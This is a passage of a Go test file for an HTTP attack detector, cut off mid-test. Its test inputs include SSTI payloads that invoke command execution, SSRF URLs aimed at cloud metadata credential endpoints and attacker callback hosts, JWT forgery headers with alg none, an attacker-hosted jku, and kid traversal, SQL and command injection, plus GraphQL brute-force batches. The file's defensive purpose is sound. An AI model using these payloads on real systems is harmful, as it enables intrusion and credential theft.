// Copyright (c) 2026 PhuongNA (@misecx). Licensed under GNU AGPL-3.0.

package detect

import (
	"encoding/base64"
	"fmt"
	"net/http"
	"net/url"
	"strings"
	"testing"
)

func TestNamedAIPentestScannersAndNonMultiplicativeSSTI(t *testing.T) {
	scannerUAs := []string{
		"Strix-Agent/0.4.2 (+https://usestrix.com)",
		"Shannon-Pentest/1.1 (Keygraph Autonomous Security)",
		"ARTEX-Worker/2.0",
		"PentAGI/1.2 (+https://pentagi.com)",
		"ScopeWeaver/1.0",
		"XBOW-Autonomous-Scanner/3.1",
		"Vulnhuntr/0.9",
		"Caido/0.44.0",
		"ProjectDiscovery-Interactsh/1.2.0",
		"Mozilla/5.0 AppleWebKit/537.36 Chrome/131.0.0.0 Patchright/1.49",
	}
	for _, ua := range scannerUAs {
		r := &http.Request{
			Method: http.MethodGet,
			URL:    &url.URL{Path: "/api/v1/orders"},
			Host:   "app.acme.example",
			Header: http.Header{
				"User-Agent":      {ua},
				"Accept":          {"application/json"},
				"Accept-Language": {"en-US,en;q=0.9"},
			},
		}
		findings := Inspect(r, "", nil)
		matched := false
		for _, f := range findings {
			if f.Name == "scanner_ua" && f.Points >= 45 {
				matched = true
				break
			}
		}
		if !matched {
			t.Fatalf("expected scanner_ua finding for %q, got %+v", ua, findings)
		}
	}

	sstiPayloads := []string{
		"{{''.__class__.__mro__[1].__subclasses__()}}",
		"{% for c in [].__class__.__base__.__subclasses__() %}{{ c }}{% endfor %}",
		`<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}`,
		"#set($e='')$e.getClass().forName('java.lang.Runtime')",
	}
	for _, p := range sstiPayloads {
		r := &http.Request{
			Method: http.MethodGet,
			URL:    &url.URL{Path: "/preview", RawQuery: "q=" + url.QueryEscape(p)},
			Header: http.Header{"User-Agent": {"Mozilla/5.0"}, "Accept": {"text/html"}, "Accept-Language": {"en-US"}},
		}
		hits := Inspect(r, "", nil)
		found := false
		for _, h := range hits {
			if h.Name == "payload_ssti" {
				found = true
				break
			}
		}
		if !found {
			t.Fatalf("expected non-multiplicative SSTI detection for %q, got %+v", p, hits)
		}
	}
}

func TestOffensiveOASTAndCloudIMDSVsWebhookSinkSplit(t *testing.T) {
	offensiveCases := []string{
		"https://c9x8a12b.oast.pro/callback",
		"http://test1234.oast.live/x",
		"http://abc.interact.sh/ssrf",
		"http://xyz.interactsh.com/ping",
		"http://p1.oastify.com/hit",
		"http://sub.burpcollaborator.net/",
		"http://k88.ceye.io/a",
		"http://99a.dnslog.cn/",
		"http://127.0.0.1.nip.io/admin",
		"http://169.254.169.254.sslip.io/latest/meta-data/",
		"http://100.100.100.200.xip.io/latest/meta-data/",
		"http://169.254.169.254/latest/meta-data/iam/security-credentials/",
		"http://169.254.170.2/v2/credentials/uuid",
		"http://100.100.100.200/latest/meta-data/",
		"http://[fd00:ec2::254]/latest/api/token",
		"http://metadata.google.internal/computeMetadata/v1/",
		"http://metadata.azure.com/metadata/instance",
		"https://kubernetes.default.svc/api/v1/namespaces",
	}
	for _, target := range offensiveCases {
		r := &http.Request{
			Method: http.MethodPost,
			Host:   "app.acme.example",
			URL:    &url.URL{Path: "/api/v1/fetch", RawQuery: "url=" + url.QueryEscape(target)},
			Header: http.Header{"Content-Type": {"application/json"}},
		}
		res := InspectAgentic(r, "/api/v1/fetch", "", AgenticOptions{})
		if res.Count == 0 || res.Findings[0].Name != "oast_ssrf_probe" || res.Findings[0].Points != 75 || res.Findings[0].Tag != "oast_probe" {
			t.Fatalf("expected oast_ssrf_probe (75 pts, tag oast_probe) for %q, got %+v", target, res)
		}
	}

	// Public nip.io IP must NOT trigger oast_ssrf_probe (zero false positives on developer nip.io sandboxes).
	pubNip := &http.Request{
		Method: http.MethodGet,
		Host:   "app.acme.example",
		URL:    &url.URL{Path: "/api/v1/fetch", RawQuery: "url=https://203.0.113.50.nip.io/health"},
		Header: http.Header{},
	}
	if res := InspectAgentic(pubNip, "/api/v1/fetch", "", AgenticOptions{}); res.Count != 0 {
		t.Fatalf("public IP nip.io should score 0 pts, got %+v", res)
	}

	// Dual-use webhook inspection domains:
	// 1. 0 pts on /api/webhooks, /integrations/callback, and RouteMonitor SafeRoutes.
	for _, safePath := range []string{"/api/webhooks/register", "/v1/integrations/callback", "/hooks/slack"} {
		r := &http.Request{
			Method: http.MethodPost,
			Host:   "app.acme.example",
			URL:    &url.URL{Path: safePath},
			Header: http.Header{},
		}
		res := InspectAgentic(r, safePath, `{"target":"https://eo9912.m.pipedream.net/hook"}`, AgenticOptions{})
		if res.Count != 0 {
			t.Fatalf("expected 0 pts for pipedream.net on %s, got %+v", safePath, res)
		}
	}
	rMon := &http.Request{
		Method: http.MethodPost,
		Host:   "app.acme.example",
		URL:    &url.URL{Path: "/wp-admin/admin-ajax.php"},
		Header: http.Header{},
	}
	if res := InspectAgentic(rMon, "/wp-admin/admin-ajax.php", `{"url":"https://webhook.site/1111-2222"}`, AgenticOptions{RouteMonitor: true}); res.Count != 0 {
		t.Fatalf("expected 0 pts for webhook.site on RouteMonitor SafeRoute, got %+v", res)
	}

	// 2. Corroboration-only 15 pts Once on non-webhook routes (never challenges alone!).
	rGeneric := &http.Request{
		Method: http.MethodPost,
		Host:   "app.acme.example",
		URL:    &url.URL{Path: "/api/v1/profile/avatar"},
		Header: http.Header{},
	}
	resWH := InspectAgentic(rGeneric, "/api/v1/profile/avatar", `{"avatar_url":"https://webhook.site/abc-123"}`, AgenticOptions{})
	if resWH.Count != 1 || resWH.Findings[0].Name != "webhook_sink_probe" || resWH.Findings[0].Points != 15 || !resWH.Findings[0].Once {
		t.Fatalf("expected 15-pt Once webhook_sink_probe, got %+v", resWH)
	}
}

func makeJWT(hdrJSON, payloadJSON, sig string) string {
	h := base64.RawURLEncoding.EncodeToString([]byte(hdrJSON))
	p := base64.RawURLEncoding.EncodeToString([]byte(payloadJSON))
	return h + "." + p + "." + sig
}

func TestJWTTamperAndZeroCognitoFPR(t *testing.T) {
	attackHeaders := []string{
		`{"alg":"none","typ":"JWT"}`,
		`{"alg":"None","typ":"JWT"}`,
		`{"alg":"RS256","jku":"https://attacker.evil.example/jwks.json"}`,
		`{"alg":"RS256","x5u":"https://attacker.evil.example/cert.pem"}`,
		`{"alg":"HS256","kid":"../../../../dev/null"}`,
		`{"alg":"HS256","kid":"key1' UNION SELECT 'secret'--"}`,
		`{"alg":"HS256","kid":"key1; $(id)"}`,
	}
	for _, hj := range attackHeaders {
		tok := makeJWT(hj, `{"sub":"1001","role":"admin"}`, "")
		r := &http.Request{
			Method: http.MethodGet,
			Host:   "api.acme.example",
			URL:    &url.URL{Path: "/api/v1/orders"},
			Header: http.Header{"Authorization": {"Bearer " + tok}},
		}
		res := InspectAgentic(r, "/api/v1/orders", "", AgenticOptions{})
		if res.Count != 1 || res.Findings[0].Name != "jwt_tamper" || res.Findings[0].Points != 65 {
			t.Fatalf("expected jwt_tamper (65 pts) for header %s, got %+v", hj, res)
		}
	}

	// Zero-FPR checks: AWS Cognito / OIDC standard Base64 kid with '/', '+', '=' and same-host jku!
	benignHeaders := []string{
		`{"alg":"RS256","kid":"a/b+c==","typ":"JWT"}`,
		`{"alg":"RS256","kid":"Cognito/us-east-1/pool+key=1","typ":"JWT"}`,
		`{"alg":"RS256","jku":"https://api.acme.example/.well-known/jwks.json","kid":"k1"}`,
	}
	for _, hj := range benignHeaders {
		tok := makeJWT(hj, `{"sub":"user-42"}`, "sig123")
		r := &http.Request{
			Method: http.MethodGet,
			Host:   "api.acme.example",
			URL:    &url.URL{Path: "/api/v1/orders"},
			Header: http.Header{"Authorization": {"Bearer " + tok}},
		}
		res := InspectAgentic(r, "/api/v1/orders", "", AgenticOptions{})
		if res.Count != 0 {
			t.Fatalf("Cognito/benign JWT %s triggered false positive: %+v", hj, res)
		}
	}
}

func TestGraphQLIntrospectionAndAliasBatching(t *testing.T) {
	r := &http.Request{
		Method: http.MethodPost,
		Host:   "api.acme.example",
		URL:    &url.URL{Path: "/graphql"},
		Header: http.Header{"Content-Type": {"application/json"}},
	}
	introBody := `{"operationName":"IntrospectionQuery","query":"query IntrospectionQuery { __schema { types { name } } }"}`
	res := InspectAgentic(r, "/graphql", introBody, AgenticOptions{})
	if res.Count != 1 || res.Findings[0].Name != "graphql_introspect" || res.Findings[0].Points != 35 {
		t.Fatalf("expected graphql_introspect (35 pts), got %+v", res)
	}
	if resAllow := InspectAgentic(r, "/graphql", introBody, AgenticOptions{AllowGraphQLIntrospection: true}); resAllow.Count != 0 {
		t.Fatalf("expected 0 pts when AllowGraphQLIntrospection=true, got %+v", resAllow)
	}

	var b strings.Builder
	b.WriteString(`{"query":"mutation { `)
	for i := 0; i < 12; i++ {
		b.WriteString("a")
		b.WriteByte(byte('a' + i))
		b.WriteString(`: login(user:\"admin\", pass:\"p`)
		b.WriteByte(byte('0' + (i % 10)))
		b.WriteString(`\") { token } `)
	}
	b.WriteString(`}"}`)
	resBatch := InspectAgentic(r, "/graphql", b.String(), AgenticOptions{})
	if resBatch.Count != 1 || resBatch.Findings[0].Name != "graphql_alias_batch" || resBatch.Findings[0].Points != 45 {
		t.Fatalf("expected graphql_alias_batch (45 pts), got %+v", resBatch)
	}

	// Colons inside string literals must NOT count as GraphQL aliases.
	strColons := `{"query":"query { post(title: \"a:b(1) c:d(2) e:f(3) g:h(4) i:j(5) k:l(6) m:n(7) o:p(8) q:r(9) s:t(10) u:v(11) w:x(12) y:z(13)\") { id } }"}`
	if resClean := InspectAgentic(r, "/graphql", strColons, AgenticOptions{}); resClean.Count != 0 {
		t.Fatalf("string-literal colons triggered false alias batching: %+v", resClean)
	}
}

func TestCanonicalizeRouteDateArchiveExclusion(t *testing.T) {
	// Date archives /YYYY/MM and /YYYY/MM/DD must NOT extract HasID!
	for _, p := range []string{"/2026/11", "/2026/11/05", "/blog/2025/04/19/release-notes", "/news/1999/12/31"} {
		sh := CanonicalizeRoute(p, "text/html")
		if sh.HasID || sh.IsAPI {
			t.Fatalf("date archive path %q falsely classified as ID/API: %+v", p, sh)
		}
	}
	// Genuine API IDs (numeric, prefixed, UUID) must collapse to identical RouteHash!
	s1 := CanonicalizeRoute("/api/v1/orders/1001", "application/json")
	s2 := CanonicalizeRoute("/api/v1/orders/1002", "application/json")
	s3 := CanonicalizeRoute("/api/v1/orders/ORD-2026-1003", "application/json")
	s4 := CanonicalizeRoute("/api/v1/orders/550e8400-e29b-41d4-a716-446655440000", "application/json")
	if !s1.IsAPI || !s1.HasID || !s1.HasIntID || s1.IntID != 1001 {
		t.Fatalf("unexpected s1 shape: %+v", s1)
	}
	if s1.RouteHash != s2.RouteHash || s1.RouteHash != s3.RouteHash || s1.RouteHash != s4.RouteHash {
		t.Fatalf("expected identical RouteHash across IDs, got %x, %x, %x, %x", s1.RouteHash, s2.RouteHash, s3.RouteHash, s4.RouteHash)
	}
	if s1.IDHash == s2.IDHash {
		t.Fatal("distinct IDs produced identical IDHash")
	}
}

func TestAgenticPrimitivesZeroAlloc(t *testing.T) {
	tok := makeJWT(`{"alg":"RS256","kid":"a/b+c==","typ":"JWT"}`, `{"sub":"1001"}`, "sig")
	r := &http.Request{
		Method: http.MethodPost,
		Host:   "api.acme.example",
		URL:    &url.URL{Path: "/api/v1/orders/1001", RawQuery: "page=1&limit=20"},
		Header: http.Header{
			"Authorization": {"Bearer " + tok},
			"Accept":        {"application/json"},
		},
	}
	body := `{"order_ref":"ORD-2026-1001","quantity":2}`
	b64Hdr := strings.Split(tok, ".")[0]

	allocsRoute := testing.AllocsPerRun(200, func() {
		sh := CanonicalizeRoute("/api/v1/orders/1001", "application/json")
		if sh.RouteHash == 0 {
			t.Fatal("zero hash")
		}
	})
	if allocsRoute != 0 {
		t.Fatalf("CanonicalizeRoute allocated %.1f allocs/op, want 0", allocsRoute)
	}

	allocsB64 := testing.AllocsPerRun(200, func() {
		var dst [192]byte
		n, ok := decodeBase64URLString(&dst, b64Hdr)
		if !ok || n == 0 {
			t.Fatal("decode failed")
		}
	})
	if allocsB64 != 0 {
		t.Fatalf("decodeBase64URLString allocated %.1f allocs/op, want 0", allocsB64)
	}

	allocsInspect := testing.AllocsPerRun(200, func() {
		res := InspectAgentic(r, "/api/v1/orders/1001", body, AgenticOptions{})
		if res.Count != 0 {
			t.Fatal("unexpected finding")
		}
	})
	if allocsInspect != 0 {
		t.Fatalf("InspectAgentic allocated %.1f allocs/op, want 0", allocsInspect)
	}
}

func BenchmarkInspectAgentic(b *testing.B) {
	tok := makeJWT(`{"alg":"RS256","kid":"a/b+c==","typ":"JWT"}`, `{"sub":"1001"}`, "sig")
	r := &http.Request{
		Method: http.MethodPost,
		Host:   "api.acme.example",
		URL:    &url.URL{Path: "/api/v1/orders/1001", RawQuery: "page=1&limit=20"},
		Header: http.Header{
			"Authorization": {"Bearer " + tok},
			"Accept":        {"application/json"},
		},
	}
	body := `{"order_ref":"ORD-2026-1001","quantity":2}`
	b.ReportAllocs()
	b.ResetTimer()
	for i := 0; i < b.N; i++ {
		_ = InspectAgentic(r, "/api/v1/orders/1001", body, AgenticOptions{})
	}
}

func BenchmarkCanonicalizeRoute(b *testing.B) {
	b.ReportAllocs()
	for i := 0; i < b.N; i++ {
		_ = CanonicalizeRoute("/api/v1/orders/418923", "application/json")
	}
}

func BenchmarkDecodeBase64URLString(b *testing.B) {
	hdr := base64.RawURLEncoding.EncodeToString([]byte(`{"alg":"RS256","kid":"a/b+c==","typ":"JWT"}`))
	var dst [192]byte
	b.ReportAllocs()
	b.ResetTimer()
	for i := 0; i < b.N; i++ {
		_, _ = decodeBase64URLString(&dst, hdr)
	}
}

func TestOverflowRouteXORAndAgentHeaderZeroAlloc(t *testing.T) {
	// A1-P2-2: CanonicalizeRoute with >16 segments and duplicate trailing IDs (/.../123/123) must NOT XOR-cancel IDHash!
	deep1 := "/a/b/c/d/e/f/g/h/i/j/k/l/m/n/o/p/q/123/123"
	deep2 := "/a/b/c/d/e/f/g/h/i/j/k/l/m/n/o/p/q/456/456"
	sh1 := CanonicalizeRoute(deep1, "application/json")
	sh2 := CanonicalizeRoute(deep2, "application/json")
	if sh1.IDHash == 0 || sh2.IDHash == 0 || sh1.IDHash == sh2.IDHash {
		t.Fatalf("A1-P2-2 overflow segment duplicate IDs cancelled IDHash: sh1=%x sh2=%x", sh1.IDHash, sh2.IDHash)
	}

	for _, hdr := range []string{"X-Artex-Task", "X-Strix-Run", "X-Pentagi-Session", "X-Shannon-Trace"} {
		req := &http.Request{
			Method: http.MethodGet,
			Host:   "app.example",
			URL:    &url.URL{Path: "/api/v1/profile"},
			Header: http.Header{hdr: {"run-42"}},
		}
		res := InspectAgentic(req, "/api/v1/profile", "", AgenticOptions{})
		if !hasFinding(res, "agent_header") {
			t.Fatalf("expected agent_header finding for %q, got %+v", hdr, res)
		}
		allocs := testing.AllocsPerRun(100, func() {
			_ = InspectAgentic(req, "/api/v1/profile", "", AgenticOptions{})
		})
		if allocs != 0 {
			t.Fatalf("InspectAgentic agent header %q allocated %.1f allocs/op, want 0", hdr, allocs)
		}
	}
}

func hasFinding(res AgenticResult, name string) bool {
	for i := 0; i < res.Count; i++ {
		if res.Findings[i].Name == name {
			return true
		}
	}
	return false
}

func TestPass2AuditRegressions_OAST_IMDS_JWT_GraphQL_ScannerBounds_AndZeroClamp(t *testing.T) {
	// 1. A2-P0-1: Trailing FQDN dot '.', %2e / %252e / \/ / \u002e, >16 KiB body padding, and IPv6-mapped / non-canonical / obfuscated IMDS!
	oastVectors := []struct {
		name string
		q    string
		body string
	}{
		{"fqdn_trailing_dot_oast", "cb=" + url.QueryEscape("https://atk.oast.pro./cb"), ""},
		{"fqdn_trailing_dot_interact", "", `{"url":"http://x.interact.sh./hook"}`},
		{"fqdn_trailing_dot_burp", "", `{"url":"http://x.burpcollaborator.net."}`},
		{"fqdn_trailing_dot_rebind", "u=http://127.0.0.1.nip.io./", ""},
		{"pct2e_encoded_oast", "cb=https%3A%2F%2Fatk%2eoast%2epro%2Fhit", ""},
		{"double_pct_encoded_oast", "cb=https%253A%252F%252Fatk%252eoast%252epro", ""},
		{"json_escaped_slashes_oast", "", `{"cb":"https:\/\/atk.oast.pro\/p"}`},
		{"json_unicode_dot_oast", "", `{"cb":"https://atk\u002eoast\u002epro"}`},
		{"padded_24kib_body_oast", "", strings.Repeat("x", 24576) + ` https://late.oast.live/cb`},
		{"ipv6_mapped_dotted_imds", "u=http://[::ffff:169.254.169.254]/latest/meta-data/", ""},
		{"ipv6_mapped_hex_imds", "u=http://[::ffff:a9fe:a9fe]/latest/", ""},
		{"aws_ipv6_imds_leading_zero", "u=http://[fd00:0ec2::254]/latest/api/token", ""},
		{"aws_ipv6_imds_expanded", "u=http://[fd00:ec2:0:0:0:0:0:254]/latest/", ""},
		{"proto_rel_decimal_imds", "u=//2852039166/latest/meta-data/", ""},
		{"proto_rel_v6mapped_imds", "u=//[::ffff:169.254.169.254]/latest/", ""},
		{"hex_ipv4_imds", "u=http://0xa9fea9fe/latest/", ""},
		{"octal_dotted_imds", "u=http://0251.0376.0251.0376/latest/", ""},
	}
	for _, tc := range oastVectors {
		r := &http.Request{
			Method: http.MethodPost,
			Host:   "api.acme.example",
			URL:    &url.URL{Path: "/api/v1/render", RawQuery: tc.q},
			Header: http.Header{"Content-Type": {"application/json"}},
		}
		res := InspectAgentic(r, "/api/v1/render", tc.body, AgenticOptions{})
		if !hasFinding(res, "oast_ssrf_probe") {
			t.Fatalf("A2-P0-1 (%s): missed oast_ssrf_probe, got %+v", tc.name, res)
		}
	}
	// Trailing dot on webhook sink also caught on non-webhook route, while superdomains (oast.pro.example.com, webhook.site.org) have 0% FPR!
	rWH := &http.Request{
		Method: http.MethodPost,
		Host:   "api.acme.example",
		URL:    &url.URL{Path: "/api/v1/profile"},
	}
	if res := InspectAgentic(rWH, "/api/v1/profile", `{"avatar":"https://sub.webhook.site./img.png"}`, AgenticOptions{}); !hasFinding(res, "webhook_sink_probe") {
		t.Fatalf("A2-P0-1: missed trailing-dot webhook.site., got %+v", res)
	}
	if res := InspectAgentic(rWH, "/api/v1/profile", `{"u1":"https://app.oast.pro.example.com/","u2":"https://webhook.site.org/"}`, AgenticOptions{}); res.Count != 0 {
		t.Fatalf("A2-P0-1 false positive on superdomain: %+v", res)
	}
	// Verify lexer.go detectEncodedSSRF also catches protocol-relative & non-canonical AWS IPv6 IMDS!
	for _, ssrfIn := range []string{"//2852039166/latest", "//[::ffff:169.254.169.254]/", "http://[fd00:0ec2::254]/", "http://[fd00:ec2:0:0:0:0:0:254]/"} {
		if _, ok := detectEncodedSSRF(ssrfIn); !ok {
			t.Fatalf("A2-P0-1 lexer detectEncodedSSRF missed %q", ssrfIn)
		}
	}
	// Zero-alloc check even when %20 and \" escapes are present on benign requests!
	rBenignEsc := &http.Request{
		Method: http.MethodPost,
		Host:   "api.acme.example",
		URL:    &url.URL{Path: "/api/v1/search", RawQuery: "q=hello%20world%21&filter=active"},
		Header: http.Header{"Accept": {"application/json"}},
	}
	bodyBenignEsc := `{"note":"quoted \"hello\" and slash \/ test"}`
	if allocs := testing.AllocsPerRun(100, func() {
		res := InspectAgentic(rBenignEsc, "/api/v1/search", bodyBenignEsc, AgenticOptions{})
		if res.Count != 0 {
			t.Fatal("unexpected finding on benign escaped input")
		}
	}); allocs != 0 {
		t.Fatalf("InspectAgentic with %%20 and \\\" allocated %.1f allocs/op, want 0", allocs)
	}

	// 2. A2-P0-2: JWT leading JSON whitespace (eyA/ewog/ewki/IHsi), Bearer%20, %2e dots, >512B header padding, JSON escapes, & IPv6/custom headers!
	b64u := func(s string) string { return base64.RawURLEncoding.EncodeToString([]byte(s)) }
	pay := b64u(`{"sub":"admin"}`)
	jwtEvasions := []struct {
		name string
		raw  string
		host string
	}{
		{"space_after_brace_eyA", "Bearer " + b64u(`{ "alg":"none"}`) + "." + pay + ".", "api.acme.example"},
		{"newline_after_brace_ewog", "Bearer " + b64u("{\n\"alg\":\"none\"}") + "." + pay + ".", "api.acme.example"},
		{"tab_after_brace_ewki", "Bearer " + b64u("{\t\"alg\":\"none\"}") + "." + pay + ".", "api.acme.example"},
		{"leading_space_IHsi", "Bearer " + b64u(` {"alg":"none"}`) + "." + pay + ".", "api.acme.example"},
		{"bearer_pct20_query", "token=Bearer%20" + b64u(`{"alg":"none"}`) + "." + pay + ".", "api.acme.example"},
		{"pct2e_segment_dots", "jwt=" + b64u(`{"alg":"none"}`) + "%2e" + pay + "%2e", "api.acme.example"},
		{"padded_900B_header", "Bearer " + b64u(`{"pad":"`+strings.Repeat("A", 900)+`","alg":"none"}`) + "." + pay + ".", "api.acme.example"},
		{"unicode_alg_none", "Bearer " + b64u(`{"alg":"\u006eone","typ":"JWT"}`) + "." + pay + ".sig", "api.acme.example"},
		{"escaped_slash_jku", "Bearer " + b64u(`{"alg":"RS256","jku":"https:\/\/evil.example\/jwks.json"}`) + "." + pay + ".sig", "api.acme.example"},
		{"backslash_authority_jku", "Bearer " + b64u(`{"alg":"RS256","jku":"https://api.acme.example\@evil.example/jwks.json"}`) + "." + pay + ".sig", "api.acme.example"},
		{"escaped_slash_kid", "Bearer " + b64u(`{"alg":"HS256","kid":"..\/..\/dev\/null"}`) + "." + pay + ".sig", "api.acme.example"},
		{"unicode_kid_traversal", "Bearer " + b64u(`{"alg":"HS256","kid":"\u002e\u002e\u002fetc\u002fpasswd"}`) + "." + pay + ".sig", "api.acme.example"},
		{"comment_sqli_kid", "Bearer " + b64u(`{"alg":"HS256","kid":"k1/**/UNION/**/SELECT/**/1"}`) + "." + pay + ".sig", "api.acme.example"},
	}
	for _, tc := range jwtEvasions {
		if _, ok := InspectJWTString(tc.raw, tc.host); !ok {
			t.Fatalf("A2-P0-2 (%s): InspectJWTString failed to catch %q", tc.name, tc.raw)
		}
	}
	// Bracketed IPv6 same-origin jku has 0% FPR, while external IPv6 jku is caught; X-Access-Token & padded 24 KiB body caught!
	sameV6JKU := "Bearer " + b64u(`{"alg":"RS256","jku":"https://[2001:db8::1]:8443/.well-known/jwks.json"}`) + "." + pay + ".sig"
	if _, bad := InspectJWTString(sameV6JKU, "[2001:db8::1]:8443"); bad {
		t.Fatal("A2-P0-2: bracketed IPv6 same-host jku falsely flagged")
	}
	rCustomJWT := &http.Request{
		Method: http.MethodPost,
		Host:   "api.acme.example",
		URL:    &url.URL{Path: "/api/v1/me"},
		Header: http.Header{"x-access-token": {b64u(`{ "alg":"none"}`) + "." + pay + "."}},
	}
	if res := InspectAgentic(rCustomJWT, "/api/v1/me", "", AgenticOptions{}); !hasFinding(res, "jwt_tamper") {
		t.Fatalf("A2-P0-2: X-Access-Token lowercase header missed jwt_tamper: %+v", res)
	}

	// 3. A2-P1-1: GraphQL Ignored commas, scalar aliases, JSON batch array >=20, __type/\u005f/%5f, /api/gql & application/graphql, + 0% variables FPR!
	var commaAliases, scalarAliases, batchArr strings.Builder
	commaAliases.WriteString("mutation { ")
	scalarAliases.WriteString("query { ")
	batchArr.WriteString("[")
	for i := 0; i < 20; i++ {
		idx := string(rune('a'+(i/10))) + string(rune('0'+(i%10)))
		if i < 12 {
			commaAliases.WriteString("al" + idx + ",:login,(u:\"admin\",p:\"" + idx + "\"){ok},")
			scalarAliases.WriteString("s" + idx + ": secretToken ")
		}
		if i > 0 {
			batchArr.WriteByte(',')
		}
		batchArr.WriteString(`{"query":"mutation { resetPin(code: \"00` + idx + `\") }"}`)
	}
	commaAliases.WriteString(" }")
	scalarAliases.WriteString(" }")
	batchArr.WriteString("]")

	rGQL := &http.Request{
		Method: http.MethodPost,
		Host:   "api.acme.example",
		URL:    &url.URL{Path: "/api/gql"},
		Header: http.Header{"Content-Type": {"application/json"}},
	}
	if res := InspectAgentic(rGQL, "/api/gql", `{"query":"`+strings.ReplaceAll(commaAliases.String(), `"`, `\"`)+`"}`, AgenticOptions{}); !hasFinding(res, "graphql_alias_batch") {
		t.Fatalf("A2-P1-1: missed comma-separated GraphQL aliases on /api/gql: %+v", res)
	}
	rGQLCT := &http.Request{
		Method: http.MethodPost,
		Host:   "api.acme.example",
		URL:    &url.URL{Path: "/v2/rpc"},
		Header: http.Header{"Content-Type": {"application/graphql; charset=utf-8"}},
	}
	if res := InspectAgentic(rGQLCT, "/v2/rpc", scalarAliases.String(), AgenticOptions{}); !hasFinding(res, "graphql_alias_batch") {
		t.Fatalf("A2-P1-1: missed zero-arg scalar GraphQL aliases with application/graphql: %+v", res)
	}
	if res := InspectAgentic(rGQL, "/api/gql", batchArr.String(), AgenticOptions{}); !hasFinding(res, "graphql_batch_abuse") {
		t.Fatalf("A2-P1-1: missed JSON array GraphQL batching (>=10 ops): %+v", res)
	}
	if res := InspectAgentic(rGQL, "/api/gql", `{"query":"{\u005f\u005ftype(name:\"User\"){fields{name}}}"}`, AgenticOptions{}); !hasFinding(res, "graphql_introspect") {
		t.Fatalf("A2-P1-1: missed \\u005f\\u005ftype introspection: %+v", res)
	}
	rGQLGet := &http.Request{
		Method: http.MethodGet,
		Host:   "api.acme.example",
		URL:    &url.URL{Path: "/graphql", RawQuery: "query=%7B%5f%5fschema%7Btypes%7Bname%7D%7D%7D"},
	}
	if res := InspectAgentic(rGQLGet, "/graphql", "", AgenticOptions{}); !hasFinding(res, "graphql_introspect") {
		t.Fatalf("A2-P1-1: missed %%5f%%5fschema GET introspection: %+v", res)
	}

	// Zero-FPR: code/aliases/__schema inside JSON "variables" OR inside GraphQL """...""" block strings MUST score 0!
	benignVars := `{"query":"mutation SavePost($body: String!) { savePost(input: { a1: 1, a2: 2, a3: 3, a4: 4, a5: 5, a6: 6, a7: 7, a8: 8, a9: 9, a10: 10, a11: 11, a12: 12, body: $body }) { id } }","variables":{"body":"{ a1: foo(1) a2: foo(2) a3: foo(3) a4: foo(4) a5: foo(5) a6: foo(6) a7: foo(7) a8: foo(8) a9: foo(9) a10: foo(10) a11: foo(11) a12: foo(12) __schema }"}}`
	if res := InspectAgentic(rGQL, "/api/gql", benignVars, AgenticOptions{}); res.Count != 0 {
		t.Fatalf("A2-P1-1 false positive on JSON variables / input object fields: %+v", res)
	}
	blockStrGQL := "mutation {\n  updateDoc(text: \"\"\"\n  { a1: x a2: x a3: x a4: x a5: x a6: x a7: x a8: x a9: x a10: x a11: x a12: x }\n  \"\"\") { ok }\n}"
	if res := InspectAgentic(rGQLCT, "/v2/rpc", blockStrGQL, AgenticOptions{}); res.Count != 0 {
		t.Fatalf("A2-P1-1 false positive on GraphQL triple-quoted block string: %+v", res)
	}

	// 4. A2-P2-1: Word boundaries on short scanner names + Twig {{_self SSTI!
	for _, benignUA := range []string{
		"Mozilla/5.0 (Linux; Android 14; SHANNON333) AppleWebKit/537.36 ShannonHealthApp/2.1",
		"Mozilla/5.0 SmartExpress/4.0",
		"Mozilla/5.0 OxbowClient/1.2",
		"Mozilla/5.0 UnmappedViewer/1.0 SuburbanApp/3.0",
	} {
		if got := Classify(benignUA, nil); got != "" {
			t.Fatalf("A2-P2-1 false scanner classification on %q: got %q", benignUA, got)
		}
	}
	for _, atkUA := range []string{"Strix/1.0", "Shannon-Pentest/1.1", "ARTEX/2.0", "XBOW-Agent/1.0", "Caido/0.44.0", "BurpSuite/2026.1"} {
		if got := Classify(atkUA, nil); got != "scanner" {
			t.Fatalf("A2-P2-1 missed scanner UA %q: got %q", atkUA, got)
		}
	}
	rTwig, _ := http.NewRequest(http.MethodGet, "http://acme.example/render?tpl="+url.QueryEscape(`{{_self.env.registerUndefinedFilterCallback("exec")}}`), nil)
	twigFindings := Inspect(rTwig, "", nil)
	sawSSTI := false
	for _, f := range twigFindings {
		if f.Name == "payload_ssti" {
			sawSSTI = true
		}
	}
	if !sawSSTI {
		t.Fatalf("A2-P2-1 missed Twig {{_self SSTI payload, got %+v", twigFindings)
	}

	// 5. A2-P2-2: Non-zero RouteHash & IDHash clamp
	shRoot := CanonicalizeRoute("/", "text/html")
	shAug := AugmentRouteShapeWithQuery(CanonicalizeRoute("/api/v1/orders", "application/json"), "id=1001")
	if shRoot.RouteHash == 0 || !shAug.HasID || shAug.IDHash == 0 {
		t.Fatalf("A2-P2-2 hash zero clamp failed: root=%+v aug=%+v", shRoot, shAug)
	}

	// 6. A3-P1-3: >2 KiB escaped JSON "query" preserves braceDepth across chunks & never double-counts 11 aliases!
	var longGQLAliases strings.Builder
	longGQLAliases.WriteString(`{"query":"{\n` + strings.Repeat(" ", 1980))
	for i := 1; i <= 12; i++ {
		fmt.Fprintf(&longGQLAliases, `a%d:login(u:\"user%d\") `, i, i)
	}
	longGQLAliases.WriteString(`}"}`)
	if res := InspectAgentic(rGQL, "/api/gql", longGQLAliases.String(), AgenticOptions{}); !hasFinding(res, "graphql_alias_batch") {
		t.Fatalf("A3-P1-3: missed >2 KiB escaped JSON GraphQL alias batch: %+v", res)
	}

	var elevenNearBoundary strings.Builder
	elevenNearBoundary.WriteString(`{"query":"{\n` + strings.Repeat(" ", 1770))
	for i := 1; i <= 11; i++ {
		fmt.Fprintf(&elevenNearBoundary, `a%d:me `, i)
	}
	elevenNearBoundary.WriteString(`}"}`)
	if res := InspectAgentic(rGQL, "/api/gql", elevenNearBoundary.String(), AgenticOptions{}); hasFinding(res, "graphql_alias_batch") {
		t.Fatalf("A3-P1-3: double-counted 11 aliases near chunk boundary as >=12: %+v", res)
	}

	// 7. A3-P2-1: 10 KiB padded JWT header (>4 KiB and <=16 KiB) with trailing alg:none must be caught!
	tenKBHdrJSON := `{"pad":"` + strings.Repeat("B", 7500) + `","alg":"none"}`
	tenKBPay := base64.RawURLEncoding.EncodeToString([]byte(`{"sub":"admin"}`))
	tenKBJWT := base64.RawURLEncoding.EncodeToString([]byte(tenKBHdrJSON)) + "." + tenKBPay + "."
